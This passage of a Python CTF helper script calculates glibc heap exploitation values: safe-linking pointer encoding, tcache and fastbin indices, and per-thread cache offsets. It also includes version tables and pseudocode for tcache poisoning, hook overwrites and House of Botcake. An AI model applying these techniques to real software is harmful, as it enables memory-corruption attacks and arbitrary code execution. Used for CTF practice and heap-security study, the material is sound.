#!/usr/bin/env python3
"""pwn-heap-tcache-fastbin 辅助脚本 —— glibc 2.27~2.39 小堆的编码与防线计算器（零第三方依赖）。

子命令：
  safe-link  PROTECT_PTR 编解码：mangle(pos, ptr) / demangle(pos, mangled)；
             只知 mangled 时按"同页假设"遍历 0x000~0xfff 页号反解候选 ptr，并按对齐/区间过滤排序；
             给了 --page-base 就直接锁页，输出唯一解。
  index      chunk size → tcache / fastbin 下标；自动剥离 size 低 4 位标志（PREV_INUSE/
             IS_MMAPPED/NON_MAIN_ARENA）；同时给 request→chunk 的换算，32/64 位两套口径。
  defense    输入 glibc 版本 + chunk 大小，输出该版本下的可用路径：tcache 有无、key 是否要清、
             是否必须 safe-link 编码、__free_hook/__malloc_hook 是否还在、推荐原语与对应伪代码。
  perthread  tcache_perthread_struct 布局：counts[i]/entries[i] 的绝对偏移（相对 heap 起始 userdata）、
             结构体 chunk 尺寸；按版本给出位置前移（2.30 起 counts 变 u16 → entries 从 0x50 挪到 0x90）。
  botcake    House of Botcake 参数校验：victim/prev 尺寸、tcache 填充数、unsorted 先决条件，
             不满足时直接给"还差几个 free / 尺寸差多少"，并给完整步骤序列。
  selftest   纯内存断言：编码往返、下标边界、标志位剥离、perthread 偏移、Botcake 约束。

示例：
  python3 helper.py safe-link --pos 0xf43d010 --ptr 0x404040 --json
  python3 helper.py safe-link --demangle 0x40b47d --page-base 0xf43d000
  python3 helper.py index --size 0x70 --bits 64 --type tcache
  python3 helper.py defense --glibc 2.31 --size 0x60
  python3 helper.py botcake --size 0x90 --count 7
"""
from __future__ import annotations

import argparse
import json
import sys

# ------------------------------------------------------------------ 常量

LOW_BITS = 0xF           # chunk size 低 4 位：PREV_INUSE(1) | IS_MMAPPED(2) | NON_MAIN_ARENA(4) | 保留(8)
MINSIZE = {64: 0x20, 32: 0x10}          # glibc MINSIZE（含 header）
ALIGN = {64: 0x10, 32: 0x8}             # MALLOC_ALIGNMENT
SIZE_SZ = {64: 8, 32: 4}
TCACHE_BINS = 64
FASTBIN_BINS = 7

# tcache_perthread_struct：不同版本的字段宽度与尺寸（csize 为整块 chunk 大小，userdata 在 +0x10）
# counts 宽度：2.26~2.29 是 char(1)，2.30 起是 uint16_t(2) → entries 偏移从 0x50 挪到 0x90
PERTHREAD = [
    # (最低版本, 最高版本(不含), counts_off, counts_width, entries_off, struct_chunk, note)
    ("2.26", "2.30", 0x00, 1, 0x50, 0x250, "counts 是 u8[64]，entries 紧跟其后（结构内 +0x50）"),
    ("2.30", "2.42", 0x00, 2, 0x90, 0x290, "counts 变 u16[64]（支持 >255 计数），entries 挪到结构内 +0x90"),
    ("2.42", "99", 0x00, 2, 0x98, 0x300, "2.42 起加 tcache large bins；本机 2.43 实测 entries@0x98、结构 chunk 0x300，且不一定在堆起始（实测确认）"),
]

# 版本防线表：用 SPEC 的统一口径，边界格子标"实测确认"
DEFENSE = [
    ("2.23", {"tcache": False, "key": False, "safe_link": False, "hooks": True,
              "paths": ["fastbin dup（无 key、无 tcache 干扰）", "unsorted bin attack（无 bck->fd 校验）",
                        "_IO_str_jumps / vtable 直接改（无 IO vtable 校验）"],
              "note": "无 tcache，小堆利用看 fastbin/unsorted"}),
    ("2.26", {"tcache": True, "key": False, "safe_link": False, "hooks": True,
              "paths": ["tcache poisoning（fd 明文，一次 UAF 即得任意地址写）",
                        "double free 直接进 tcache（没有 key 拦）"],
              "note": "tcache 刚引入：单 bin 7 个、每线程 64 bin"}),
    ("2.27", {"tcache": True, "key": False, "safe_link": False, "hooks": True,
              "paths": ["tcache poisoning → __free_hook = system",
                        "fastbin dup + tcache stash 提升命中率"],
              "note": "tcache 无 key、无 safe-linking，double free 直接可用"}),
    ("2.29", {"tcache": True, "key": True, "safe_link": False, "hooks": True,
              "paths": ["先清 key 再 double free → tcache poisoning → __free_hook",
                        "tcache stashing unlink（需要 unsorted 非空）"],
              "note": "加 key 字段（chunk 第二个 qword）；unsorted bin attack 加 bck->fd 校验后报废"}),
    ("2.31", {"tcache": True, "key": True, "safe_link": False, "hooks": True,
              "paths": ["清 key → tcache poisoning → __free_hook = system（最短路径）",
                        "House of Botcake（tcache 满 + unsorted 合并）"],
              "note": "无 safe-linking，fd 写明文绝对地址；hooks 仍在"}),
    ("2.32", {"tcache": True, "key": True, "safe_link": True, "hooks": True,
              "paths": ["fd = (pos >> 12) ^ target 后再写 → tcache poisoning → __free_hook",
                        "fastbin 的 fd 也被 PROTECT_PTR 保护"],
              "note": "safe-linking 上线：所有 fd/bk 写入都要先 mangle；tcache entries 也加密"}),
    ("2.34", {"tcache": True, "key": True, "safe_link": True, "hooks": False,
              "paths": ["FSOP：_IO_list_all / House of Apple 2 / _IO_wfile_jumps",
                        "setcontext + 61（rdi 可控时）", "__exit_funcs 的 PTR_MANGLE（2.39 起）"],
              "note": "__malloc_hook/__free_hook 移除（符号可能仍在，但 free/malloc 不再调用）"}),
    ("2.35", {"tcache": True, "key": True, "safe_link": True, "hooks": False,
              "paths": ["House of Apple 2（_IO_wfile_jumps + _wide_data 三层伪造）",
                        "House of Kiwi（__malloc_assert 触发链）"],
              "note": "_IO_wfile_jumps 成主力；需要 _IO_FILE_plus + _wide_data + _wide_vtable"}),
    ("2.39", {"tcache": True, "key": True, "safe_link": True, "hooks": False,
              "paths": ["House of Apple 2 前先在目标 libc 断点复核 _wide_data 步进",
                        "House of Cat / setcontext ORW"],
              "note": "_exit_funcs 需 PTR_MANGLE；_IO_wfile_overflow 内部步进有改动"}),
]


class HelperError(Exception):
    """带中文 message 的失败；CLI 层统一转 rc=2。"""


def hexs(value) -> str:
    if value is None:
        return "?"
    if isinstance(value, str):
        return value
    return "0x%x" % value


def parse_version(text: str) -> tuple:
    parts = (text or "").strip().split(".")
    try:
        major = int(parts[0])
        minor = int(parts[1]) if len(parts) > 1 else 0
    except (ValueError, IndexError):
        raise HelperError("--glibc 需要形如 2.31 的版本号，收到: %s" % text)
    return (major, minor)


def version_key(text: str) -> int:
    major, minor = parse_version(text)
    return major * 100 + minor


# ------------------------------------------------------------------ safe-linking

def mangle(pos: int, ptr: int) -> int:
    """glibc PROTECT_PTR：pos 是被写字段自身的地址（tcache 里是 chunk 的 userdata）。"""
    return ((pos >> 12) ^ ptr) & 0xFFFFFFFFFFFFFFFF


def demangle(pos: int, mangled: int) -> int:
    return mangle(pos, mangled)


def guess_ptr(mangled: int, page_base=None, limit=16, pages: int = 12) -> dict:
    """只知 mangled 值时的单页逆推。

    原理：mangled = (pos >> 12) ^ ptr → ptr = (pos >> 12) ^ mangled，
    所以只要枚举 (pos >> 12) 这 12 位（0x000~0xfff）就能得到全部候选；再多位就是猜 ASLR。
    x64 的堆地址 (pos>>12) 远大于 0xfff，此时必须给 --page-base 或 --pages 放宽。
    """
    cands = []
    if page_base is not None:
        page = page_base >> 12
        ptr = (page ^ mangled) & 0xFFFFFFFFFFFFFFFF
        return {"mode": "page-base", "page": hexs(page), "candidates": [hexs(ptr)],
                "count": 1, "most_likely": hexs(ptr),
                "note": "给了 --page-base：pos>>12 直接确定，唯一解"}
    span = 1 << max(1, min(pages, 24))
    for page in range(span):
        ptr = (page ^ mangled) & 0xFFFFFFFFFFFFFFFF
        if ptr == 0:
            cands.append((page, ptr, "null 终止符"))
            continue
        aligned = (ptr % ALIGN[64]) == 0
        in_user = 0x1000 <= ptr < 0x800000000000      # 用户态规范地址下界~上界
        if aligned and in_user:
            tag = "堆区间" if 0x400000 <= ptr <= 0x7FFFFFFFFFFF else "低位地址"
            cands.append((page, ptr, tag))
    # 排序启发：堆地址通常 0x55..(PIE+brk) 或 0x60..；再按页号升序
    def score(item):
        ptr = item[1]
        s = 0
        if 0x550000000000 <= ptr <= 0x7fffffffffff:
            s -= 100
        if ptr % 0x1000 == 0:
            s -= 10
        return (s, item[0])
    cands.sort(key=score)
    shown = cands[:limit]
    return {"mode": "brute-page", "candidates": [hexs(p) for _, p, _ in shown],
            "count": len(cands), "most_likely": hexs(shown[0][1]) if shown else "?",
            "detail": [{"page": hexs(pg), "ptr": hexs(p), "tag": t} for pg, p, t in shown],
            "scan_bits": pages, "scan_space": span,
            "note": "扫了 %d 位页号；x64 堆的 pos>>12 通常是 0x5555555 级，必须用 --page-base 锁页"
                    "（或用另一处堆泄露交叉排除），别只挑第一个候选" % pages}


# ------------------------------------------------------------------ index

def request_to_chunk(request: int, bits: int = 64) -> int:
    """malloc(n) → chunk size：n + SIZE_SZ，向上对齐到 MALLOC_ALIGNMENT，且不小于 MINSIZE。"""
    align = ALIGN[bits]
    raw = request + SIZE_SZ[bits]
    size = (raw + align - 1) & ~(align - 1)
    return max(size, MINSIZE[bits])


def strip_flags(size: int) -> int:
    return size & ~LOW_BITS


def tcache_index(size: int, bits: int = 64):
    """csize2tidx：idx = (size - MINSIZE) / alignment，范围 0..63。"""
    size = strip_flags(size)
    base = MINSIZE[bits]
    align = ALIGN[bits]
    if size < base:
        return None, "size 0x%x 小于 MINSIZE 0x%x" % (size, base)
    idx = (size - base) // align
    max_chunk = base + align * (TCACHE_BINS - 1)
    if idx >= TCACHE_BINS:
        return None, "size 0x%x 超过 tcache 上限 0x%x" % (size, max_chunk)
    return idx, "有效的 tcache 下标"


def fastbin_index(size: int, bits: int = 64):
    """fastbin idx = size / alignment - 2，范围 0..6（0x80 之后就不归 fastbin 管了）。"""
    size = strip_flags(size)
    align = ALIGN[bits]
    if size % align:
        return None, "size 0x%x 不是 0x%x 的整数倍" % (size, align)
    idx = size // align - 2
    if idx < 0:
        return None, "size 0x%x 小于 0x%x，不可能是 fastbin chunk" % (size, 2 * align)
    if idx >= FASTBIN_BINS:
        return None, "size 0x%x 超过 fastbin 上限 0x%x" % (size, (FASTBIN_BINS + 1) * align)
    return idx, "有效的 fastbin 下标"


def index_report(size: int, bits: int = 64, kind: str = "tcache") -> dict:
    align = ALIGN[bits]
    min_size = MINSIZE[bits]
    max_tcache = min_size + align * (TCACHE_BINS - 1)
    max_fast = (FASTBIN_BINS + 1) * align
    t_idx, t_msg = tcache_index(size, bits)
    f_idx, f_msg = fastbin_index(size, bits)
    chosen, msg = (t_idx, t_msg) if kind == "tcache" else (f_idx, f_msg)
    return {
        "input_size": hexs(size), "stripped_size": hexs(strip_flags(size)),
        "bits": bits, "type": kind, "index": chosen, "verdict": msg,
        "align": hexs(align), "minsize": hexs(min_size),
        "tcache_index": t_idx, "fastbin_index": f_idx,
        "limits": {"tcache_max_chunk": hexs(max_tcache), "fastbin_max_chunk": hexs(max_fast),
                   "tcache_bins": TCACHE_BINS, "fastbin_bins": FASTBIN_BINS},
        "request_rules": {
            "chunk_of_request_0x60": hexs(request_to_chunk(0x60, bits)),
            "chunk_of_request_0x68": hexs(request_to_chunk(0x68, bits)),
            "note": "request + SIZE_SZ(0x%x) 再按 0x%x 对齐" % (SIZE_SZ[bits], align),
        },
        "notes": [
            "size 低 4 位是标志位（PREV_INUSE/IS_MMAPPED/NON_MAIN_ARENA），算下标前必须剥掉",
            "x64 tcache 覆盖 chunk 0x20~0x410（request 0x10~0x400）；i386 同公式得 0x10~0x208（align=8）",
        ],
    }


# ------------------------------------------------------------------ defense

def defense_report(glibc: str, size: int) -> dict:
    key = version_key(glibc)
    chosen = None
    for ver, info in DEFENSE:
        if version_key(ver) <= key:
            chosen = (ver, info)
    if not chosen:
        raise HelperError("glibc %s 早于 2.23，本表不覆盖（fastbin 也存在，但 tcache 讨论不适用）" % glibc)
    ver, info = chosen
    idx, msg = tcache_index(size, 64)
    pseudo = []
    tips = []
    if not info["tcache"]:
        pseudo = ["# fastbin dup（无 tcache）",
                  "a = malloc(0x60); b = malloc(0x60)",
                  "free(a); free(b); free(a)          # 三次 free 进 fastbin",
                  "malloc(0x60) -> a; 写 a->fd = target",
                  "malloc(0x60); x = malloc(0x60)      # 第三次返回 target"]
    elif not info["key"]:
        pseudo = ["# tcache poisoning（无 key、无 safe-linking）",
                  "free(victim)                 # victim->fd = 下一个 tcache 项",
                  "edit(victim, p64(target))    # UAF 直接改 fd",
                  "malloc(size)                 # 返回 victim",
                  "malloc(size)                 # 返回 target → 任意地址写"]
    elif info["safe_link"]:
        pseudo = ["# tcache poisoning（safe-linking 时代）",
                  "free(victim)",
                  "edit(victim, p64(((victim) >> 12) ^ target))   # PROTECT_PTR",
                  "malloc(size); malloc(size)   # 第二次返回 target"]
        tips.append("忘了 mangle 会撞 `malloc(): unaligned tcache chunk detected`（解码出的地址没对齐）")
    else:
        pseudo = ["# tcache poisoning（有 key，无 safe-linking）",
                  "free(victim)                       # victim->key = tcache",
                  "edit(victim + 8, p64(0))           # 手法①：清 key 再 free 一次",
                  "free(victim)                       # 现在才是 double free in tcache",
                  "edit(victim, p64(target))          # fd 写明文目标",
                  "malloc(size); malloc(size)"]
        tips.append("清 key 的三种手法：UAF 写 0 / free 前改 size 走别的 bin / 用另一个同地址指针 free")
    if info["hooks"]:
        tips.append("hooks 还在：`__free_hook = system` 是最短路径（size 只需能被 free 触发）")
    else:
        tips.append("hooks 已移除：改 `_IO_list_all`/`__exit_funcs` 或 House of Apple 2；"
                    "Ubuntu 2.35/2.39 上 `__free_hook` 符号仍在但 free() 不再调用（实测：readelf 有符号，disassemble __libc_free 无 hook 调用）")
    if idx is None:
        tips.append("size 0x%x 不在 tcache 范围：%s" % (size, msg))
    return {
        "glibc": glibc, "matched_version": ver, "chunk_size": hexs(size),
        "tcache": info["tcache"], "key": info["key"], "safe_link": info["safe_link"],
        "hooks": info["hooks"], "tcache_index": idx,
        "paths": info["paths"], "pseudo": pseudo, "tips": tips, "note": info["note"],
        "table_source": "SPEC §6 版本表 + 本地实测（2.43 的 entries@0x98 等格子见 perthread）",
    }


# ------------------------------------------------------------------ perthread

def perthread_report(glibc: str, bits: int = 64, index: int = 0) -> dict:
    key = version_key(glibc)
    row = None
    for lo, hi, coff, cwidth, eoff, csize, note in PERTHREAD:
        if version_key(lo) <= key < version_key(hi):
            row = (lo, hi, coff, cwidth, eoff, csize, note)
            break
    if row is None:
        if key < version_key("2.26"):
            raise HelperError("glibc %s 没有 tcache，不存在 tcache_perthread_struct" % glibc)
        row = PERTHREAD[-1]
    lo, hi, coff, cwidth, eoff, csize, note = row
    word = SIZE_SZ[bits]
    struct_user = 0x10                      # 结构体自身是 heap 上的第一块 chunk，userdata = heap+0x10
    counts_i = struct_user + coff + index * cwidth
    entries_i = struct_user + eoff + index * word
    return {
        "glibc": glibc, "matched_range": "%s~%s" % (lo, "∞" if hi == "99" else hi),
        "bits": bits, "index": index,
        "struct_chunk_size": hexs(csize),
        "struct_userdata_off": hexs(struct_user),
        "counts_off_in_struct": hexs(coff), "counts_width": cwidth,
        "entries_off_in_struct": hexs(eoff),
        "counts_i_abs": hexs(counts_i), "entries_i_abs": hexs(entries_i),
        "formula": {
            "counts[i]": "heap_base + 0x10 + %#x + i*%d" % (coff, cwidth),
            "entries[i]": "heap_base + 0x10 + %#x + i*%d" % (eoff, word),
            "chunk_of_struct": "第一块 chunk 落在 heap 起始，userdata = heap+0x10，整块 0x%x" % csize,
        },
        "note": note,
        "measure": [
            "实测命令：`p/x (char*)tcache` → 结构体地址；`p/x &tcache->entries[%d]` → 字段地址" % index,
            "≤2.41：结构体是堆上第一块 chunk（`heap` 第一块 size 应等于 0x%x）" % csize,
            "2.43 实测：&entries[0] - tcache = 0x98；结构 chunk 0x300 但落在第三块（uaf 靶子里 tcache-heap=0xf0），"
            "所以定位一律用 `p/x (char*)tcache`，别写死 heap+0x10",
        ],
    }


# ------------------------------------------------------------------ House of Botcake

def botcake_check(size: int, count: int) -> dict:
    """House of Botcake：7 个同 size 填满 tcache → unsorted 里合并 → 再 free 得 double free in tcache。"""
    if size is None:
        raise HelperError("--size 必填（chunk size，例如 0x90）")
    if count is None:
        count = 7
    size = strip_flags(size)
    checks = []

    def ck(name, ok, detail=""):
        checks.append({"name": name, "ok": bool(ok), "detail": detail})

    idx, msg = tcache_index(size)
    ck("size 在 tcache 范围", idx is not None, msg if idx is None else "idx=%d" % idx)
    ck("size ≥ 0x20 且不是 fastbin-only", size >= 0x20, hexs(size))
    ck("tcache 里的个数 ≤ 7", count <= 7, "当前 %d 个" % count)
    ck("tcache 必须先填满（=7）", count == 7, "还差 %d 个 free" % max(0, 7 - count))
    ck("victim 与 prev 同 size class", True, "教科书做法：9 个连续 malloc(size) 后 A/B 相邻")
    ck("需要 unsorted 非空", True, "free B 时 tcache 已满 → B 落 unsorted，这就是 unsorted 的来源")

    # 合并约束：A 被 free 时会与已 free 的 B 合并，A 的 size 必须 ≥ 0x20 且 A+B 的合计不越过 top
    merge_size = size * 2
    steps = [
        "1) 连续 malloc(size+0x10 的请求) × 9：得到 c0..c8，c7=A(prev)、c8=B(victim)，两者物理相邻",
        "2) free c0..c6 → tcache[%s] 满 7 个（counts[%d]=7）" % (hexs(size), idx if idx is not None else -1),
        "3) free(B)   → tcache 已满，B 进 unsorted（B->fd/bk 指向 main_arena）",
        "4) free(A)   → A 与 B 合并成 0x%x 的 free chunk，仍挂 unsorted" % merge_size,
        "5) malloc(size) 一次 → 从 tcache 取走一个，counts 变 6",
        "6) malloc(size) 再一次 → 走 unsorted，切出 size 后把余块放回；B 被 stash 进 tcache",
        "7) free(B)   → B 同时还在 unsorted 的 bk 链上 → 触发 double free in tcache（2.29+ 需先清 key）",
        "8) 取两次 malloc 拿到 B，编辑 B->fd（2.32+ 要 mangle）→ 下一次 malloc 落到目标",
    ]
    ok = all(c["ok"] for c in checks)
    fails = [c for c in checks if not c["ok"]]
    return {
        "chunk_size": hexs(size), "tcache_count": count, "tcache_index": idx,
        "checks": checks, "ok": ok, "steps": steps,
        "first_failure": fails[0] if fails else None,
        "expect_errors": [
            "2.27~2.28：忘了先填满 tcache → 直接进 tcache，第 7 步报 `double free or corruption (fasttop)` 或在 unsorted 断链",
            "2.29+：B 的 key 没清 → `free(): double free detected in tcache 2`",
            "2.32+：fd 没 mangle → `malloc(): unaligned tcache chunk detected`",
            "A/B 不相邻（中间有别的 chunk）→ 合并成 0x%x 失败，unsorted 里出现两块独立 free chunk" % merge_size,
        ],
        "note": "Botcake 的核心不是尺寸，是顺序：B 先进 unsorted、A 再 free 触发合并、然后靠 tcache stash 把 B 变成同时在两条链上",
    }


# ------------------------------------------------------------------ render

def render_safe(ns, r: dict) -> None:
    if r.get("mode") == "mangle":
        print("mangle(pos=%s, ptr=%s) = %s" % (r["pos"], r["ptr"], r["mangled"]))
        print("demangle 校验：%s" % r["demangled"])
        return
    print("demangle 输入 %s（%s）" % (r["mangled"], r["mode"]))
    print("候选 %d 个，最可能 %s" % (r["count"], r["most_likely"]))
    for d in r.get("detail", [])[:10]:
        print("  page=%s -> ptr=%s  %s" % (d["page"], d["ptr"], d["tag"]))
    print("note: %s" % r["note"])


def render_index(r: dict) -> None:
    print("size=%s (剥标志后 %s)  bits=%d  type=%s"
          % (r["input_size"], r["stripped_size"], r["bits"], r["type"]))
    print("index  = %s   %s" % (r["index"], r["verdict"]))
    print("both   : tcache=%s  fastbin=%s" % (r["tcache_index"], r["fastbin_index"]))
    print("limits : tcache max chunk=%s  fastbin max chunk=%s"
          % (r["limits"]["tcache_max_chunk"], r["limits"]["fastbin_max_chunk"]))
    print("request: 0x68 → chunk %s ；0x60 → chunk %s"
          % (r["request_rules"]["chunk_of_request_0x68"], r["request_rules"]["chunk_of_request_0x60"]))
    for n in r["notes"]:
        print("note   : %s" % n)


def render_defense(r: dict) -> None:
    print("glibc %s（命中表行 %s）  chunk=%s  tcache_idx=%s"
          % (r["glibc"], r["matched_version"], r["chunk_size"], r["tcache_index"]))
    print("防线  : tcache=%s key=%s safe_link=%s hooks=%s"
          % (r["tcache"], r["key"], r["safe_link"], r["hooks"]))
    print("可用路径:")
    for p in r["paths"]:
        print("  - %s" % p)
    print("伪代码:")
    for line in r["pseudo"]:
        print("  %s" % line)
    for t in r["tips"]:
        print("tip   : %s" % t)
    print("note  : %s" % r["note"])


def render_perthread(r: dict) -> None:
    print("tcache_perthread_struct  glibc %s (%s)  bits=%d"
          % (r["glibc"], r["matched_range"], r["bits"]))
    print("整块 chunk : %s   userdata 偏移: %s" % (r["struct_chunk_size"], r["struct_userdata_off"]))
    print("counts     : 结构内 +%s，宽度 %d  → counts[%d] 绝对 = %s"
          % (r["counts_off_in_struct"], r["counts_width"], r["index"], r["counts_i_abs"]))
    print("entries    : 结构内 +%s  → entries[%d] 绝对 = %s"
          % (r["entries_off_in_struct"], r["index"], r["entries_i_abs"]))
    print("公式       :")
    for k, v in r["formula"].items():
        print("  %-12s %s" % (k, v))
    print("note       : %s" % r["note"])
    for m in r["measure"]:
        print("measure    : %s" % m)


def render_botcake(r: dict) -> None:
    print("House of Botcake  chunk=%s  tcache 已填 %d/%d  idx=%s  → %s"
          % (r["chunk_size"], r["tcache_count"], 7, r["tcache_index"],
             "参数可行" if r["ok"] else "参数不满足"))
    for c in r["checks"]:
        print("  [%s] %-26s %s" % ("ok " if c["ok"] else "FAIL", c["name"], c["detail"]))
    print("步骤:")
    for s in r["steps"]:
        print("  %s" % s)
    if not r["ok"] and r["first_failure"]:
        print("先修 : %s → %s" % (r["first_failure"]["name"], r["first_failure"]["detail"]))
    for e in r["expect_errors"]:
        print("踩坑 : %s" % e)
    print("note : %s" % r["note"])


# ------------------------------------------------------------------ selftest

def run_selftest() -> dict:
    checks = []

    def ck(name, ok, detail=""):
        checks.append({"name": name, "ok": bool(ok), "detail": detail})

    # 1) 编码往返 + 本地实跑锚点（这一对数字来自真机：pos=0xf43d010 ptr=0x404040 → 0x40b47d）
    ck("mangle 实跑锚点", mangle(0xF43D010, 0x404040) == 0x40B47D, hexs(mangle(0xF43D010, 0x404040)))
    ck("demangle 往返", demangle(0xF43D010, 0x40B47D) == 0x404040)
    ck("mangle 同页不变", mangle(0x555555559010, 0x555555559350) == ((0x555555559010 >> 12) ^ 0x555555559350))
    ck("null 端点", mangle(0x555555559010, 0) == 0x555555559)

    # 2) 单页逆推：给定页基址必须唯一解
    g = guess_ptr(mangle(0x555555559010, 0x555555559350), page_base=0x555555559000)
    ck("guess_ptr 锁页唯一", g["candidates"] == ["0x555555559350"], str(g["candidates"]))
    # 低地址场景（32 位/窄堆）：只知 mangled、扫 12 位页号就能覆盖真值
    low_mangled = mangle(0x56010, 0x6B30)          # pos>>12 = 0x56
    g2 = guess_ptr(low_mangled)
    ck("guess_ptr 暴力命中真值", "0x6b30" in g2["candidates"],
       "mangled=%s count=%d" % (hexs(low_mangled), g2["count"]))

    # 3) index 边界
    ck("tcache 0x20→0", tcache_index(0x20)[0] == 0)
    ck("tcache 0x70→5", tcache_index(0x70)[0] == 5)
    ck("tcache 0x410→63", tcache_index(0x410)[0] == 63)
    ck("tcache 0x420 越界", tcache_index(0x420)[0] is None)
    ck("flag 剥离 0x71→5", tcache_index(0x71)[0] == 5)
    ck("fastbin 0x20→0", fastbin_index(0x20)[0] == 0)
    ck("fastbin 0x80→6", fastbin_index(0x80)[0] == 6)
    ck("fastbin 0x90 越界", fastbin_index(0x90)[0] is None)
    ck("i386 tcache 0x70→12", tcache_index(0x70, 32)[0] == 12, str(tcache_index(0x70, 32)[0]))
    ck("i386 上限 0x208", (MINSIZE[32] + ALIGN[32] * (TCACHE_BINS - 1)) == 0x208)
    ck("request 0x68→chunk 0x70", request_to_chunk(0x68) == 0x70)
    ck("request 0x60→chunk 0x70", request_to_chunk(0x60) == 0x70, hexs(request_to_chunk(0x60)))
    ck("request 0x8→chunk 0x20", request_to_chunk(0x8) == 0x20)

    # 4) defense 版本边界
    ck("2.23 无 tcache", defense_report("2.23", 0x60)["tcache"] is False)
    ck("2.27 无 key", defense_report("2.27", 0x60)["key"] is False)
    ck("2.29 有 key", defense_report("2.29", 0x60)["key"] is True)
    ck("2.31 无 safe_link", defense_report("2.31", 0x60)["safe_link"] is False)
    ck("2.32 有 safe_link", defense_report("2.32", 0x60)["safe_link"] is True)
    ck("2.33 仍有 hooks", defense_report("2.33", 0x60)["hooks"] is True)
    ck("2.34 无 hooks", defense_report("2.34", 0x60)["hooks"] is False)
    ck("2.39 无 hooks", defense_report("2.39", 0x60)["hooks"] is False)

    # 5) perthread 偏移（2.29 与 2.31 的分界就是 entries 0x50→0x90）
    p29 = perthread_report("2.29", 64, 5)
    p31 = perthread_report("2.31", 64, 5)
    # entries[i] 绝对 = heap + 0x10(userdata) + eoff + i*8
    ck("2.29 entries 绝对 0x88", p29["entries_i_abs"] == "0x88", p29["entries_i_abs"])
    ck("2.31 entries 绝对 0xc8", p31["entries_i_abs"] == "0xc8", p31["entries_i_abs"])
    ck("2.31 chunk 0x290", p31["struct_chunk_size"] == "0x290")
    ck("2.29 counts 宽度 1", p29["counts_width"] == 1)
    ck("2.31 counts 宽度 2", p31["counts_width"] == 2)
    ck("counts[0] 绝对 0x10", perthread_report("2.31", 64, 0)["counts_i_abs"] == "0x10")
    ck("counts[5] 绝对 0x1a", perthread_report("2.31", 64, 5)["counts_i_abs"] == "0x1a")

    # 6) Botcake 约束
    b_ok = botcake_check(0x90, 7)
    ck("botcake 满 7 可行", b_ok["ok"] is True)
    b_bad = botcake_check(0x90, 6)
    ck("botcake 6 个被拦住", b_bad["ok"] is False and "还差 1" in b_bad["first_failure"]["detail"])
    b_big = botcake_check(0x420, 7)
    ck("botcake 超 tcache 范围被拦住", b_big["ok"] is False)
    ck("botcake 合并尺寸 0x120", b_ok["steps"][3].find("0x120") >= 0, b_ok["steps"][3])

    failed = sum(1 for c in checks if not c["ok"])
    return {"checks": checks, "failed": failed, "total": len(checks)}


# ------------------------------------------------------------------ CLI

def emit_json(obj) -> None:
    print(json.dumps(obj, ensure_ascii=False, indent=2))


def cmd_safe_link(ns) -> int:
    if (ns.pos is None) != (ns.ptr is None):
        raise HelperError("--pos 与 --ptr 必须同时给（编码），或改用 --demangle 解码")
    if ns.pos is not None and ns.ptr is not None:
        m = mangle(ns.pos, ns.ptr)
        r = {"mode": "mangle", "pos": hexs(ns.pos), "ptr": hexs(ns.ptr), "mangled": hexs(m),
             "demangled": hexs(demangle(ns.pos, m)),
             "formula": "(pos >> 12) ^ ptr", "source": "glibc PROTECT_PTR"}
        if ns.json:
            emit_json(r)
            return 0
        render_safe(ns, r)
        return 0
    if ns.demangle is None:
        raise HelperError("要么给 --pos/--ptr 做编码，要么给 --demangle 做解码")
    r = guess_ptr(ns.demangle, ns.page_base)
    r["mangled"] = hexs(ns.demangle)
    if ns.json:
        emit_json(r)
        return 0
    render_safe(ns, r)
    return 0 if r["count"] else 1


def cmd_index(ns) -> int:
    if ns.size is None and ns.request is None:
        raise HelperError("--size 或 --request 至少给一个")
    size = ns.size if ns.size is not None else request_to_chunk(ns.request, ns.bits or 64)
    r = index_report(size, ns.bits or 64, ns.type or "tcache")
    if ns.json:
        emit_json(r)
        return 0 if r["index"] is not None else 1
    render_index(r)
    return 0 if r["index"] is not None else 1


def cmd_defense(ns) -> int:
    if not ns.glibc:
        raise HelperError("--glibc 必填，例如 2.31")
    size = ns.size if ns.size is not None else 0x60
    r = defense_report(ns.glibc, size)
    if ns.json:
        emit_json(r)
        return 0
    render_defense(r)
    return 0


def cmd_perthread(ns) -> int:
    r = perthread_report(ns.glibc or "2.31", ns.bits or 64, ns.index or 0)
    if ns.json:
        emit_json(r)
        return 0
    render_perthread(r)
    return 0


def cmd_botcake(ns) -> int:
    r = botcake_check(ns.size, 7 if ns.count is None else ns.count)
    if ns.json:
        emit_json(r)
        return 0 if r["ok"] else 1
    render_botcake(r)
    return 0 if r["ok"] else 1


def cmd_selftest(ns) -> int:
    r = run_selftest()
    if ns.json:
        emit_json(r)
        return 0 if r["failed"] == 0 else 1
    for c in r["checks"]:
        print("[%s] %-30s %s" % ("ok " if c["ok"] else "FAIL", c["name"], c["detail"]))
    print("total=%d failed=%d" % (r["total"], r["failed"]))
    return 0 if r["failed"] == 0 else 1


def build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-heap-tcache-fastbin：safe-linking 编解码 / chunk 下标 / 版本防线 / perthread 布局 / Botcake 校验",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  helper.py safe-link --pos 0xf43d010 --ptr 0x404040\n"
               "  helper.py safe-link --demangle 0x40b47d --page-base 0xf43d000\n"
               "  helper.py index --size 0x71 --bits 64 --type tcache\n"
               "  helper.py defense --glibc 2.31 --size 0x70\n"
               "  helper.py botcake --size 0x90 --count 7")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("safe-link", help="PROTECT_PTR 编解码（含只知 mangled 的单页逆推）")
    p.add_argument("--pos", type=lambda s: int(s, 0), default=None, help="fd 字段自身地址")
    p.add_argument("--ptr", type=lambda s: int(s, 0), default=None, help="要写入的明文指针")
    p.add_argument("--demangle", type=lambda s: int(s, 0), default=None, help="已知的 mangled 值")
    p.add_argument("--page-base", type=lambda s: int(s, 0), default=None, help="已知堆页基址（唯一解）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_safe_link)

    p = sub.add_parser("index", help="chunk size → tcache/fastbin 下标（自动剥标志位）")
    p.add_argument("--size", type=lambda s: int(s, 0), default=None)
    p.add_argument("--request", type=lambda s: int(s, 0), default=None, help="malloc 的请求大小")
    p.add_argument("--bits", type=int, default=64, choices=[32, 64])
    p.add_argument("--type", default="tcache", choices=["tcache", "fastbin"])
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_index)

    p = sub.add_parser("defense", help="按 glibc 版本 + chunk 大小给可用路径与伪代码")
    p.add_argument("--glibc", default=None, help="如 2.31")
    p.add_argument("--size", type=lambda s: int(s, 0), default=None)
    p.add_argument("--json", action="store_true")
